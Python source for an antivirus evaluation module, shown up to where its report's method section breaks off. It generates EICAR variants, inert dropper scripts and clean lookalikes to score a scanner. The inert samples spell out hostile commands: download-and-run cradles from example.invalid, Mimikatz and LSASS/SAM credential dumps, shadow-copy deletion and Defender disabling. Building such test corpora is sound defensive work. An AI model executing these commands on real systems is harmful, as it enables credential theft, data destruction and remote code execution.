"""`sentinel eval`: measure the detection pipeline on safe, synthetic material (Phase 3A item 3).

What this is: a labelled corpus generated on the fly, made only of

* the EICAR test string, delivered the ways AMTSO feature-settings checks deliver it
  (plain, renamed, padded, inside zip / nested zip / gzip / tar);
* inert scripts that carry known dropper patterns as text (WSH dropper, PowerShell
  download cradle, shadow-copy wiping, credential-tool command strings) and do nothing;
* disguised file names (double extension, padding, .scr);
* high-entropy files with an executable header (what a packed binary looks like);
* benign lookalikes that share one trait with the above and must stay clean
  (normal scripts, docs that mention PowerShell, compressed data, ordinary archives,
  multi-dot document names, a low-entropy executable stub, ...).

Every file is scanned by the scanner `sentinel scan` builds (same checks, same rules,
same thresholds), with the cache off and an empty allowlist.

What this is NOT: a real-world malware catch rate. Nothing here is malware. The
malicious-labelled samples were written by the same people who wrote the rules, to
exercise the rules; a high score here says the pipeline works end to end, not that
Sentinel catches real threats at that rate. Do not quote it as one.

The source of this module is itself scanned by the false-positive gate, so every
pattern a rule looks for is split into pieces and joined at run time.
"""

from __future__ import annotations

import copy
import gzip
import io
import json
import os
import platform
import random
import sys
import tarfile
import time
import zipfile
from dataclasses import asdict, dataclass, field
from pathlib import Path
from typing import Any

from sentinel.config import Config
from sentinel.scanner.checks import EICAR, Allowlist, gate_score

MALICIOUS, CLEAN = "malicious", "clean"
TRAIN, TEST = "train", "test"  # TEST: evaluation_heldout.py, never used while changing detection logic
TEST3C = "test3c"  # evaluation_heldout_3c.py: written before the Phase 3C detection changes
BASELINE_PATH = Path(__file__).parent / "data" / "eval_baseline.json"
TIERS = ("high", "suspicious", "informational")


def j(*parts: str) -> str:
    """Join pieces so this source never contains the pattern it builds."""
    return "".join(parts)


@dataclass
class Sample:
    name: str  # relative path in the corpus
    label: str  # malicious | clean
    category: str
    description: str
    expect_tier: str | None = None  # a YARA tier that should fire (None: no expectation)
    data: bytes = field(default=b"", repr=False)
    mode: int = 0o644


@dataclass
class Outcome:
    name: str
    label: str
    category: str
    description: str
    score: int
    quarantine: bool  # score >= threshold
    flagged: bool  # score > 0
    checks: list[str]
    tiers: list[str]
    expect_tier: str | None
    tier_hit: bool | None
    error: str | None = None
    why: str = ""  # for a sample below the threshold: what held it back


# ---- the corpus ------------------------------------------------------------------------------
ARCHIVE_MTIME = 1_700_000_000  # every archive member gets this time, so the corpus is byte-reproducible


def _zip(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for n, d in members.items():
            # A fixed time, as _tar and _gz use: writestr(name, ...) stamps the current time, so the corpus
            # was not byte-reproducible (two builds straddling a 2-second boundary differed).
            zi = zipfile.ZipInfo(n, date_time=time.gmtime(ARCHIVE_MTIME)[:6])
            zi.compress_type = zipfile.ZIP_DEFLATED
            zi.external_attr = 0o644 << 16
            zf.writestr(zi, d)
    return buf.getvalue()


def _tar(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for n, d in members.items():
            ti = tarfile.TarInfo(n)
            ti.size = len(d)
            ti.mtime = ARCHIVE_MTIME
            tf.addfile(ti, io.BytesIO(d))
    return buf.getvalue()


def _gz(data: bytes) -> bytes:
    return gzip.compress(data, mtime=0)


INERT = b"' Inert Gleyde Sentinel evaluation sample. Text only; it does nothing if opened.\n"


def corpus(seed: int = 3141) -> list[Sample]:
    rnd = random.Random(seed)  # nosec B311 - seeded RNG for a reproducible synthetic test corpus
    rand = rnd.randbytes
    wsh = j("WScript", ".Shell")
    xhr = j("MSXML2", ".XMLHTTP")
    run = j(".Ru", "n(")
    stream = j("ADODB", ".Stream")
    ps = j("power", "shell")
    dls = j("Download", "String")
    iex = j("Invoke-", "Expression")
    wc = j("Net.", "WebClient")
    vss = j("vssadmin", " delete", " shadows")
    wbadmin = j("wbadmin", " delete", " catalog")
    mimi = j("Invoke-", "Mimi", "katz")
    lsa = j("lsadump", "::sam")
    sek = j("sekurlsa", "::logonpasswords")

    dropper_js = (f"// {INERT.decode().strip()}\n/*\nvar s = new ActiveXObject(\"{wsh}\");\n"
                  f"var h = new ActiveXObject(\"{xhr}\");\nvar o = new ActiveXObject(\"{stream}\");\n"
                  f"s{run}\"payload.exe\");\n*/\n").encode()
    dropper_vbs = (INERT.decode() + f"' Set s = CreateObject(\"{wsh}\")\n' Set h = CreateObject(\"{xhr}\")\n"
                   f"' s{run}\"x\")\n").encode()
    cradle = (f"# {INERT.decode()[2:].strip()}\n# {ps} -nop -w hidden -c \"{iex} (New-Object {wc}).{dls}"
              f"('http://example.invalid/a')\"\n").encode()
    b64 = "".join(rnd.choice("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789") for _ in range(120))
    enc = f"REM {INERT.decode()[2:].strip()}\nREM {ps} -e {b64}\n".encode()
    wipe = f"REM {INERT.decode()[2:].strip()}\nREM {vss} /all /quiet\nREM {wbadmin}\n".encode()
    cred = f"# {INERT.decode()[2:].strip()}\n# {mimi} -Command '{sek}'\n# {lsa}\n".encode()
    mz = b"MZ\x90\x00" + b"\x00" * 60
    elf = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 56
    eicar_pad = EICAR + b" " * 20  # trailing whitespace is allowed by the EICAR definition

    m: list[Sample] = [
        Sample("eicar/eicar.com", MALICIOUS, "eicar", "EICAR test file", "high", EICAR),
        Sample("eicar/eicar.txt", MALICIOUS, "eicar", "EICAR renamed to .txt", "high", EICAR),
        Sample("eicar/eicar_padded.com", MALICIOUS, "eicar", "EICAR with allowed trailing whitespace", "high",
               eicar_pad),
        Sample("eicar/eicar_com.zip", MALICIOUS, "archive", "EICAR inside a zip", None,
               _zip({"eicar.com": EICAR})),
        Sample("eicar/eicarcom2.zip", MALICIOUS, "archive", "EICAR inside a zip inside a zip", None,
               _zip({"eicar_com.zip": _zip({"eicar.com": EICAR})})),
        Sample("eicar/eicar.com.gz", MALICIOUS, "archive", "EICAR gzip-compressed", None, _gz(EICAR)),
        Sample("eicar/eicar.tar", MALICIOUS, "archive", "EICAR inside a tar", None, _tar({"eicar.com": EICAR})),
        Sample("scripts/update.js", MALICIOUS, "dropper", "inert WSH dropper pattern (.js)", "suspicious",
               dropper_js),
        Sample("scripts/update.vbs", MALICIOUS, "dropper", "inert WSH dropper pattern (.vbs)", "suspicious",
               dropper_vbs),
        Sample("scripts/cradle.ps1", MALICIOUS, "dropper", "inert PowerShell download cradle", "suspicious",
               cradle),
        Sample("scripts/run.bat", MALICIOUS, "dropper", "inert PowerShell encoded command", "suspicious", enc),
        Sample("scripts/cleanup.bat", MALICIOUS, "dropper", "inert shadow-copy wiping commands", "suspicious",
               wipe),
        Sample("scripts/tools.ps1", MALICIOUS, "dropper", "inert credential-tool command strings", "suspicious",
               cred),
        Sample("archives/scripts.zip", MALICIOUS, "archive", "zip holding the inert .js dropper", None,
               _zip({"update.js": dropper_js})),
        Sample("disguised/invoice.pdf.exe", MALICIOUS, "disguise", "double extension, PE header", None,
               mz + INERT, 0o644),
        Sample("disguised/scan_2024.jpg.scr", MALICIOUS, "disguise", "double extension + screensaver", None,
               mz + INERT),
        Sample("disguised/contract.docx      .exe", MALICIOUS, "disguise", "padded double extension", None,
               mz + INERT),
        Sample("disguised/photos.zip.js", MALICIOUS, "disguise", "archive name hiding a dropper script", None,
               dropper_js),
        Sample("disguised/statement.pdf.exe.gz", MALICIOUS, "archive",
               "gzip holding a double-extension PE stub", None, _gz(mz + INERT)),
        Sample("packed/setup_x64.exe", MALICIOUS, "entropy", "PE header + random body (packed-looking)", None,
               mz + rand(256 * 1024)),
        Sample("packed/helper", MALICIOUS, "entropy", "ELF header + random body, executable bit", None,
               elf + rand(128 * 1024), 0o755),
    ]

    c: list[Sample] = [
        Sample("clean/app.js", CLEAN, "lookalike", "ordinary script", None,
               b"function add(a, b) { return a + b; }\nconsole.log(add(2, 3));\n"),
        Sample("clean/deploy.ps1", CLEAN, "lookalike", "PowerShell admin script, no cradle", None,
               b"Get-ChildItem C:\\logs | Where-Object { $_.Length -gt 1MB } | Remove-Item -WhatIf\n"),
        Sample("clean/ps_notes.md", CLEAN, "lookalike", "docs that mention PowerShell and downloads", None,
               f"# Notes\nUse {ps} to check updates. The {dls[:8]} helper fetches a page.\n".encode()),
        Sample("clean/backup.bat", CLEAN, "lookalike", "lists shadow copies (read-only)", None,
               b"@echo off\nvssadmin list shadows\n"),
        Sample("clean/macro_help.txt", CLEAN, "lookalike", "text naming one dropper object", None,
               f"The {wsh} object can open programs. We do not use it.\n".encode()),
        Sample("clean/report.final.v2.pdf", CLEAN, "lookalike", "multi-dot document name", None,
               b"%PDF-1.7\n% harmless\n" + b" " * 200),
        Sample("clean/archive.zip", CLEAN, "lookalike", "ordinary zip of text files", None,
               _zip({"a.txt": b"hello\n" * 100, "b.csv": b"x,y\n1,2\n" * 50})),
        Sample("clean/data.tar", CLEAN, "lookalike", "ordinary tar", None, _tar({"r.txt": b"report\n" * 200})),
        Sample("clean/logs.gz", CLEAN, "lookalike", "gzip-compressed log", None, _gz(b"INFO ok\n" * 5000)),
        Sample("clean/random.bin", CLEAN, "entropy-lookalike", "random bytes, not executable", None,
               rand(128 * 1024)),
        Sample("clean/photo.jpg", CLEAN, "entropy-lookalike", "JPEG header + random body", None,
               b"\xff\xd8\xff\xe0\x00\x10JFIF\x00" + rand(96 * 1024)),
        Sample("clean/backup.zip", CLEAN, "entropy-lookalike", "zip of random data", None,
               _zip({"blob.bin": rand(64 * 1024)})),
        Sample("clean/installer.exe", CLEAN, "lookalike", "low-entropy PE stub, normal name", None,
               mz + b"This program cannot be run in DOS mode.\r\n" + b"\x00" * 4096),
        Sample("clean/build.sh", CLEAN, "lookalike", "shell script, executable bit", None,
               b"#!/bin/sh\nset -e\nmake all\n", 0o755),
        Sample("clean/eicar_info.txt", CLEAN, "lookalike", "text about EICAR without the string", None,
               b"EICAR publishes a harmless antivirus test file. This note does not contain it.\n"),
        Sample("clean/eicar_partial.txt", CLEAN, "lookalike", "first half of the EICAR string only", None,
               EICAR[:34]),
    ]

    # ---- Phase 3B additions to TRAIN (seen while changing logic) ----------------------------
    sched = j("Register-", "Scheduled", "Task")
    iwr = j("Invoke-", "Web", "Request")
    mp_set = j("Set-", "Mp", "Preference")
    mp_add = j("Add-", "Mp", "Preference")
    bcd = j("bcd", "edit")
    coms = j("coms", "vcs.dll")
    b64s = j("From", "Base64", "String")
    runkey = j("Software\\Microsoft\\Windows\\Current", "Version\\Run")
    shx = j("Shell", "Execute")

    def rem(lines: list[str], mark: str = "REM") -> bytes:
        return ("\n".join([f"{mark} {INERT.decode()[2:].strip()}"] + [f"{mark} {x}" for x in lines]) + "\n").encode()

    m += [
        # No YARA expectation: the starter cradle rule needs the word "powershell", which a .ps1 need not contain.
        Sample("train/persist.ps1", MALICIOUS, "dropper", "inert download-execute plus scheduled-task persistence",
               None, rem([f"{iex} ({iwr} http://example.invalid/p.ps1).Content",
                                  f"{sched} -TaskName Updater -Action $a -Trigger $t"], "#")),
        Sample("train/stager.sh", MALICIOUS, "dropper", "inert shell stager: curl | sh plus cron persistence", None,
               rem(["curl -fsSL http://example.invalid/i.sh | sh",
                    "(crontab -l; echo '@reboot /tmp/.x') | crontab -"], "#")),
        Sample("train/defender_off.ps1", MALICIOUS, "evasion", "inert Defender switch-off and exclusion", None,
               rem([f"{mp_set} -DisableRealtimeMonitoring $true", f"{mp_add} -ExclusionPath C:\\Users\\Public"],
                   "#")),
        Sample("train/ransom_prep.cmd", MALICIOUS, "dropper", "inert ransomware preparation (backups, recovery)",
               "suspicious", rem([f"{vss} /all /quiet", f"{bcd} /set {{default}} recoveryenabled No"])),
        Sample("train/lsass.bat", MALICIOUS, "credential", "inert LSASS dump and SAM export", None,
               rem([f"rundll32 {coms}, MiniDump 624 C:\\t\\l.dmp full", "reg save HKLM\\SAM C:\\t\\s"])),
        Sample("train/runkey.vbs", MALICIOUS, "dropper", "inert WSH dropper with Run-key persistence", "suspicious",
               INERT + f"' Set s = CreateObject(\"{wsh}\")\n' Set h = CreateObject(\"{xhr}\")\n"
                       f"' s.RegWrite \"HKCU\\{runkey}\\u\", \"x\"\n' s{run}\"x\")\n".encode()),
        Sample("train/invoice.tar.gz", MALICIOUS, "archive", "tar.gz holding the inert PowerShell cradle", None,
               _gz(_tar({"invoice/open.ps1": cradle}))),
        Sample("train/nested.zip", MALICIOUS, "archive", "zip in a zip holding the inert .js dropper", None,
               _zip({"inner.zip": _zip({"doc.js": dropper_js})})),
        Sample("train/report.pdf.hta", MALICIOUS, "disguise", "disguised HTA that fetches and runs a payload", None,
               f"<!-- {INERT.decode().strip()} -->\n<script>/* var h = new ActiveXObject('{xhr}');\n"
               f"new ActiveXObject('Shell.Application').{shx}('p.exe'); */</script>\n".encode()),
        Sample("train/b64.ps1", MALICIOUS, "dropper", "inert base64-decode-and-run", None,
               rem([f"{iex} ([Text.Encoding]::UTF8.GetString([Convert]::{b64s}($p)))"], "#")),
    ]
    c += [
        Sample("train/clean/backup_task.bat", CLEAN, "lookalike", "admin script creating a nightly backup task",
               None, b"@echo off\nschtasks /create /tn NightlyBackup /tr C:\\backup\\run.cmd /sc daily /st 01:00\n"),
        Sample("train/clean/enable_web.sh", CLEAN, "lookalike", "enables a web server service", None,
               b"#!/bin/sh\nset -e\napt-get install -y nginx\nsystemctl enable nginx\n", 0o755),
        Sample("train/clean/get_tool.sh", CLEAN, "lookalike", "vendor installer one-liner (curl | sh)", None,
               b"#!/bin/sh\ncurl --proto '=https' -sSf https://example.com/install.sh | sh\n", 0o755),
        Sample("train/clean/quickscan.ps1", CLEAN, "lookalike", "starts a Defender quick scan", None,
               b"Start-MpScan -ScanType QuickScan\nGet-MpComputerStatus | Select AMRunningMode\n"),
        Sample("train/clean/shadows.ps1", CLEAN, "lookalike", "lists shadow copies", None,
               f"Get-CimInstance {j('Win32_', 'Shadow', 'Copy')} | Select-Object ID, InstallDate\n".encode()),
        Sample("train/clean/encode.ps1", CLEAN, "lookalike", "encodes a string to base64 (no execution)", None,
               b"$b = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('report'))\nWrite-Output $b\n"),
        Sample("train/clean/api.js", CLEAN, "lookalike", "web page script that fetches JSON", None,
               b"fetch('https://api.example.com/items').then(r => r.json()).then(show);\n"),
        Sample("train/clean/parse.js", CLEAN, "lookalike", "regular expressions with exec()", None,
               b"const re = /(\\d+)-(\\d+)/g; let m; while ((m = re.exec(s)) !== null) { out.push(m[1]); }\n"),
        Sample("train/clean/crontab_list.sh", CLEAN, "lookalike", "prints the crontab", None,
               b"#!/bin/sh\ncrontab -l\n", 0o755),
        Sample("train/clean/rotate.ps1", CLEAN, "lookalike", "deletes old backup files (not shadow copies)", None,
               b"Get-ChildItem D:\\Backups -Filter *.bak | Where-Object LastWriteTime -lt (Get-Date).AddDays(-30) |"
               b" Remove-Item\n"),
        Sample("train/clean/docs.zip", CLEAN, "lookalike", "zip of markdown notes", None,
               _zip({"notes/a.md": b"# Notes\n" * 40, "notes/b.md": b"- item\n" * 60})),
        Sample("train/clean/tools.tar.gz", CLEAN, "lookalike", "tar.gz holding an ordinary build script", None,
               _gz(_tar({"tools/build.sh": b"#!/bin/sh\nmake\n"}))),
        Sample("train/clean/index.html", CLEAN, "lookalike", "web page with a script tag", None,
               b"<html><body><script>document.title = 'Hi';</script></body></html>\n"),
        Sample("train/clean/settings.json", CLEAN, "lookalike", "config with a base64 value", None,
               ('{"logo": "' + "".join(rnd.choice("ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/") for _ in range(300))
                + '"}\n').encode()),
        Sample("train/clean/setup.cmd", CLEAN, "lookalike", "silent MSI install", None,
               b"@echo off\nmsiexec /i C:\\Installers\\app.msi /qn /norestart\n"),
        Sample("train/clean/profile.ps1", CLEAN, "lookalike", "PowerShell profile with aliases", None,
               b"Set-Alias ll Get-ChildItem\nfunction prompt { \"PS $(Get-Location)> \" }\n"),
    ]
    return m + c


def write_corpus(dest: Path, samples: list[Sample]) -> None:
    for s in samples:
        p = dest / s.name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(s.data)
        try:
            os.chmod(p, s.mode)
        except OSError:
            pass


# ---- scoring ---------------------------------------------------------------------------------
def _eval_config(cfg: Config) -> Config:
    c = copy.deepcopy(cfg)
    c.scanner.odd_locations = []  # the corpus lives in a temp folder: location is not measured
    c.scanner.cache = False
    # Measure the rules as written. The shipped clean-system list differs by OS (Windows switches off more
    # rules than Linux), so applying it would make the same corpus score differently on each OS; its cost
    # is measured separately (tests/test_clean_system_3d.py) and stated in the report.
    c.rules.clean_system_list = False
    return c


def _score(sc: Any, root: Path, samples: list[Sample], threshold: int) -> list[Outcome]:
    by_path = {os.path.normcase(str(Path(r.path).resolve())): r for r in sc.scan(root)}
    outcomes: list[Outcome] = []
    for s in samples:
        r = by_path.get(os.path.normcase(str((root / s.name).resolve())))
        if r is None:
            outcomes.append(Outcome(s.name, s.label, s.category, s.description, 0, False, False, [], [],
                                    s.expect_tier, False if s.expect_tier else None, "not scanned"))
            continue
        tiers = sorted({str((f.info or {}).get("tier")) for f in r.findings
                        if "yara:" in f.check and (f.info or {}).get("tier")})
        outcomes.append(Outcome(
            s.name, s.label, s.category, s.description, r.score, r.score >= threshold, r.score > 0,
            sorted({f.check for f in r.findings if f.points > 0 or "yara:" in f.check}), tiers, s.expect_tier,
            (s.expect_tier in tiers) if s.expect_tier else None, r.error or r.skipped,
            "" if r.score >= threshold else (gate_score(r.findings, threshold)[1]
                                             or f"score {r.score} is below the threshold {threshold}")))
    return outcomes


def run(cfg: Config, workdir: Path, seed: int = 3141, heldout_seed: int = 2718) -> dict[str, Any]:
    """Scan the TRAIN corpus and the held-out TEST corpus; report each separately."""
    from sentinel.core import build_scanner
    from sentinel.evaluation_heldout import heldout
    from sentinel.evaluation_heldout_3c import heldout_3c

    ecfg = _eval_config(cfg)
    sc = build_scanner(ecfg, use_cache=False, workers=1)
    sc.allowlist = Allowlist()
    threshold = ecfg.quarantine.threshold
    out: dict[str, Any] = {}
    for split, samples in ((TRAIN, corpus(seed)), (TEST, heldout(heldout_seed)), (TEST3C, heldout_3c())):
        root = workdir / split
        write_corpus(root, samples)
        out[split] = summarise(_score(sc, root, samples, threshold))
    yara = getattr(sc, "yara_status", None)
    out["meta"] = {
        "seed": seed, "heldout_seed": heldout_seed, "threshold": threshold, "platform": platform.platform(),
        "python": sys.version.split()[0], "yara_active": bool(yara and getattr(yara, "active", False)),
        "community_ruleset": bool(cfg.rules.use_active_ruleset and (cfg.rulesets_dir / "active").exists()),
        "generated_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }
    return out


def _rate(n: int, d: int) -> float | None:
    return round(100.0 * n / d, 1) if d else None


def summarise(outcomes: list[Outcome]) -> dict[str, Any]:
    mal = [o for o in outcomes if o.label == MALICIOUS]
    cln = [o for o in outcomes if o.label == CLEAN]
    cats: dict[str, dict[str, Any]] = {}
    for o in mal:
        c = cats.setdefault(o.category, {"samples": 0, "detected": 0, "flagged": 0})
        c["samples"] += 1
        c["detected"] += o.quarantine
        c["flagged"] += o.flagged
    tiers = {}
    for t in TIERS:
        exp = [o for o in mal if o.expect_tier == t]
        tiers[t] = {"fired_on_malicious": sum(t in o.tiers for o in mal),
                    "fired_on_clean": sum(t in o.tiers for o in cln),
                    "expected": len(exp), "expected_and_fired": sum(bool(o.tier_hit) for o in exp)}
    return {
        "malicious": {"samples": len(mal), "detected": sum(o.quarantine for o in mal),
                      "flagged": sum(o.flagged for o in mal),
                      "detection_rate": _rate(sum(o.quarantine for o in mal), len(mal)),
                      "flag_rate": _rate(sum(o.flagged for o in mal), len(mal))},
        "clean": {"samples": len(cln), "false_positives": sum(o.quarantine for o in cln),
                  "flagged": sum(o.flagged for o in cln),
                  "fp_rate": _rate(sum(o.quarantine for o in cln), len(cln)),
                  "flag_rate": _rate(sum(o.flagged for o in cln), len(cln))},
        "by_category": cats,
        "by_tier": tiers,
        "samples": [asdict(o) for o in outcomes],
    }


# ---- regression baseline ---------------------------------------------------------------------
def _compare_split(name: str, res: dict[str, Any], base: dict[str, Any]) -> list[str]:
    out = []
    m, c = res["malicious"], res["clean"]
    if (m["detection_rate"] or 0) < (base["detection_rate"] or 0) or m["detected"] < base["malicious_detected"]:
        out.append(f"{name}: detection fell: {m['detected']} of {m['samples']} ({m['detection_rate']}%; "
                   f"baseline {base['malicious_detected']} of {base['malicious_samples']}, {base['detection_rate']}%)")
    if (c["fp_rate"] or 0) > (base["fp_rate"] or 0) or c["false_positives"] > base["clean_false_positives"]:
        out.append(f"{name}: false positives rose: {c['false_positives']} of {c['samples']} ({c['fp_rate']}%; "
                   f"baseline {base['clean_false_positives']}, {base['fp_rate']}%)")
    if c["flagged"] > base["clean_flagged"]:
        out.append(f"{name}: clean files flagged rose: {c['flagged']} (baseline {base['clean_flagged']})")
    missed_now = {s["name"] for s in res["samples"] if s["label"] == MALICIOUS and not s["quarantine"]}
    newly = sorted(missed_now - set(base.get("missed", [])))
    if newly:
        out.append(f"{name}: newly missed: " + ", ".join(newly))
    fp_now = {s["name"] for s in res["samples"] if s["label"] == CLEAN and s["quarantine"]}
    new_fp = sorted(fp_now - set(base.get("false_positives", [])))
    if new_fp:
        out.append(f"{name}: new false positives: " + ", ".join(new_fp))
    return out


def compare(result: dict[str, Any], baseline: dict[str, Any]) -> list[str]:
    """Regressions against the committed baseline, per split (empty list: no regression).

    Fails when held-out (TEST) detection falls, when either split's clean false-positive rate
    rises, and on TRAIN regressions too (a newly missed or newly mis-quarantined sample)."""
    out = []
    for split in (TRAIN, TEST, TEST3C):
        if split not in result:
            continue
        if split not in baseline:
            out.append(f"baseline has no '{split}' section: regenerate it with sentinel eval --write-baseline")
            continue
        out += _compare_split(split.upper(), result[split], baseline[split])
    return out


def _baseline_split(res: dict[str, Any]) -> dict[str, Any]:
    return {
        "malicious_samples": res["malicious"]["samples"],
        "malicious_detected": res["malicious"]["detected"],
        "detection_rate": res["malicious"]["detection_rate"],
        "clean_samples": res["clean"]["samples"],
        "clean_false_positives": res["clean"]["false_positives"],
        "fp_rate": res["clean"]["fp_rate"],
        "clean_flagged": res["clean"]["flagged"],
        "missed": sorted(s["name"] for s in res["samples"] if s["label"] == MALICIOUS and not s["quarantine"]),
        "false_positives": sorted(s["name"] for s in res["samples"] if s["label"] == CLEAN and s["quarantine"]),
    }


def baseline_from(result: dict[str, Any]) -> dict[str, Any]:
    return {
        "note": "Synthetic corpus only (sentinel eval). Starter rules, no community ruleset. Not a real-world rate. "
                "TEST is the held-out set (sentinel/evaluation_heldout.py).",
        TRAIN: _baseline_split(result[TRAIN]),
        TEST: _baseline_split(result[TEST]),
        **({TEST3C: _baseline_split(result[TEST3C])} if TEST3C in result else {}),
    }


def load_baseline(path: Path = BASELINE_PATH) -> dict[str, Any] | None:
    try:
        return json.loads(path.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return None


# ---- report ----------------------------------------------------------------------------------
LIMITS = """\
## What this measures, and what it does not

- **This measures the pipeline on synthetic material. It is NOT a real-world malware catch rate.**
  No real malware was used. Every "malicious" sample is a harmless file written to look like a threat to
  the checks and rules that Sentinel ships, by the people who wrote those checks and rules. A high number
  here means the scanner, archive handling, YARA tiers and scoring work end to end, nothing more.
- Real threats are packed, obfuscated, new, and written to avoid exactly these patterns. Sentinel's real
  detection rate on them is unknown and is certainly lower than the number above.
- "Held out" means the TEST files were not looked at while the logic changed. They were still written by the
  same person, who knew what the scanner looks for. A truly independent test needs samples from someone else.
- The clean corpus is small and hand-made (lookalikes that share one trait with a threat). Its
  false-positive rate is a regression signal, not a field false-positive rate. The FP gate for the
  community ruleset (DETECTION_REPORT.md) runs over thousands of real clean system files and is the
  better guide to real false positives.
- The location signal ("odd location") is switched off for the run: the corpus sits in a temporary folder.
  Files are freshly written, so "recently changed executable" can fire, as it would for a freshly dropped
  file.
- The community ruleset is used only if one is promoted on this machine (see "Run" below).
- "Detected" means the file reached the quarantine threshold, i.e. `sentinel scan` would quarantine it.
  "Flagged" means it scored above zero (listed in the report, not quarantined).
"""


def _pct(v: float | None) -> str:
    return "n/a" if v is None else f"{v:.1f}%"


def _split_section(title: str, res: dict[str, Any]) -> list[str]:
    m, c = res["malicious"], res["clean"]
    lines = [
        f"## {title}", "",
        "| | Samples | Would be quarantined | Flagged (score > 0) |",
        "|---|---|---|---|",
        f"| Synthetic threats | {m['samples']} | {m['detected']} ({_pct(m['detection_rate'])}) | "
        f"{m['flagged']} ({_pct(m['flag_rate'])}) |",
        f"| Clean lookalikes | {c['samples']} | {c['false_positives']} ({_pct(c['fp_rate'])}) | "
        f"{c['flagged']} ({_pct(c['flag_rate'])}) |",
        "", "| Kind of synthetic threat | Samples | Would be quarantined | Flagged |", "|---|---|---|---|",
    ]
    for k, v in sorted(res["by_category"].items()):
        lines.append(f"| {k} | {v['samples']} | {v['detected']} | {v['flagged']} |")
    lines += ["", "| Rule tier | Fired on threats | Fired on clean files | Expected to fire | Expected and fired |",
              "|---|---|---|---|---|"]
    for t, v in res["by_tier"].items():
        lines.append(f"| {t} | {v['fired_on_malicious']} | {v['fired_on_clean']} | {v['expected']} | "
                     f"{v['expected_and_fired']} |")
    lines += ["", "<details><summary>Every sample</summary>", "",
              "| Sample | Label | What it is | Score | Result | Signals |", "|---|---|---|---|---|---|"]
    for x in res["samples"]:
        if x["label"] == MALICIOUS:
            r = "detected" if x["quarantine"] else ("flagged only" if x["flagged"] else "**missed**")
        else:
            r = "**false positive**" if x["quarantine"] else ("flagged" if x["flagged"] else "clean")
        name = x["name"].replace("|", "\\|")
        lines.append(f"| `{name}` | {x['label']} | {x['description']} | {x['score']} | {r} | "
                     f"{', '.join(x['checks']) or '-'} |")
    lines += ["", "</details>", ""]
    missed = [x for x in res["samples"] if x["label"] == MALICIOUS and not x["quarantine"]]
    if missed:
        lines += ["Not quarantined:", ""]
        lines += [f"- `{x['name']}` (score {x['score']}): {x.get('why') or 'below the threshold'}" for x in missed]
        lines.append("")
    fps = [x for x in res["samples"] if x["label"] == CLEAN and x["quarantine"]]
    if fps:
        lines += ["False positives (clean files that would be quarantined):", ""]
        lines += [f"- `{x['name']}` (score {x['score']}): {x['description']}; signals {', '.join(x['checks'])}"
                  for x in fps]
        lines.append("")
    return lines


def render_markdown(result: dict[str, Any]) -> str:
    meta, tr, te = result["meta"], result[TRAIN], result[TEST]
    lines = [
        "# Gleyde Sentinel: synthetic detection evaluation",
        "",
        "> **Synthetic material only. NOT a real-world malware catch rate.** Nothing here is malware: every "
        "\"threat\" is a harmless file written by the same people who wrote the detection logic. Read the "
        "limits below before quoting any number from this page.",
        "",
        f"Generated {meta['generated_at']} by `sentinel eval` on {meta['platform']}, Python {meta['python']}. "
        f"Quarantine threshold {meta['threshold']}. YARA "
        f"{'active' if meta['yara_active'] else 'NOT active (YARA checks did not run)'}; community ruleset "
        f"{'used' if meta['community_ruleset'] else 'not used (starter rules only)'}. Rules are measured as "
        "written: the shipped per-platform clean-system list (rules that matched files on real, clean "
        "operating systems) is not applied here, and on a real install it lowers detection of some of "
        "these samples (see OVERNIGHT_LOG.md, Phase 3D item 2).",
        "",
        "## Summary",
        "",
        "| Set | Threats quarantined | Clean files quarantined (false positives) | Clean files flagged |",
        "|---|---|---|---|",
        f"| **TEST (held out)** | {te['malicious']['detected']} / {te['malicious']['samples']} "
        f"({_pct(te['malicious']['detection_rate'])}) | {te['clean']['false_positives']} / {te['clean']['samples']} "
        f"({_pct(te['clean']['fp_rate'])}) | {te['clean']['flagged']} |",
        *([f"| TEST 3C (held out, Phase 3C) | {result[TEST3C]['malicious']['detected']} / "
           f"{result[TEST3C]['malicious']['samples']} ({_pct(result[TEST3C]['malicious']['detection_rate'])}) | "
           f"{result[TEST3C]['clean']['false_positives']} / {result[TEST3C]['clean']['samples']} "
           f"({_pct(result[TEST3C]['clean']['fp_rate'])}) | {result[TEST3C]['clean']['flagged']} |"]
          if TEST3C in result else []),
        f"| TRAIN | {tr['malicious']['detected']} / {tr['malicious']['samples']} "
        f"({_pct(tr['malicious']['detection_rate'])}) | {tr['clean']['false_positives']} / {tr['clean']['samples']} "
        f"({_pct(tr['clean']['fp_rate'])}) | {tr['clean']['flagged']} |",
        "",
        "**TEST is the number to quote, with the caveats below.** TRAIN is the set the detection logic was "
        "developed against, so it flatters the logic by construction.",
        "",
    ]
    lines += _split_section("TEST: held-out set (sentinel/evaluation_heldout.py)", te)
    if TEST3C in result:
        lines += _split_section("TEST 3C: Phase 3C held-out set (sentinel/evaluation_heldout_3c.py)", result[TEST3C])
    lines += _split_section("TRAIN: development set (sentinel/evaluation.py)", tr)
    lines += [
        "## Method", "",
        "1. Two corpora are generated from fixed seeds (same bytes every run) and written to a temporary folder:",
        "   * **TRAIN** (`corpus()` in `sentinel/evaluation.py`): EICAR delivered the ways AMTSO feature-settings "
        "checks use, inert scripts with dropper text, disguised names, packed-looking executables, Phase 3B "
        "behaviour samples, and clean lookalikes. The Phase 3B logic changes were made while looking at it.",
        "   * **TEST** (`heldout()` in `sentinel/evaluation_heldout.py`): written after the Phase 3B logic was "
        "frozen and run once. It uses different commands for the same behaviours, different obfuscation, "
        "languages and wrappers, and different clean lookalikes. The logic was not changed after seeing its "
        "result.",
        "   * **TEST 3C** (`heldout_3c()` in `sentinel/evaluation_heldout_3c.py`): written before the Phase 3C "
        "changes (in-memory loading, deeper archive nesting) and scored once with the old logic first: 0 of 10 "
        "threats quarantined. Two Phase 3B TEST misses (`loader.ps1`, `archives/deep.zip`) were the named gaps "
        "Phase 3C set out to close, so TEST is no longer blind for those two.",
